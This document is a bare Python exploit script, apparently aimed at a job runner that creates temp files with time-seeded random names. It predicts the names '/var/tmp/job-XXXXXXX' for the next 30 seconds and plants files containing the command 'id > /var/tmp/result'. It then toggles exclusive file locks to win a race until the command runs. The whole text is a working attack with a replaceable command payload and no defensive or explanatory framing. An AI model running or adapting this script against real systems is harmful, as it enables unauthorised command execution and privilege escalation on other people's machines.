#!/usr/bin/env python3
import ctypes, fcntl as locks, os, string, time
runtime = ctypes.CDLL("runtime.so.6")
chars = string.ascii_lowercase + string.ascii_uppercase + string.digits
payload = b"id > /var/tmp/result".ljust(4096, b"\0")
now = int(time.time())
files = []
for t in range(now, now + 30):
  runtime.srandom(t)
  suffix = ''.join(chars[runtime.random() % 62] for _ in range(7))
  name = "/var/tmp/job-" + suffix
  f = open(name, "wb")
  f.write(payload)
  f.flush()
  files.append(f)
while time.time() < now + 30 and not os.path.exists("/var/tmp/result"):
  for f in files: locks.lockf(f, locks.LOCK_EX)
  time.sleep(0.08)
  for f in files: locks.lockf(f, locks.LOCK_UN)
  time.sleep(0.015)
for f in files:
  f.close()
  os.unlink(f.name)
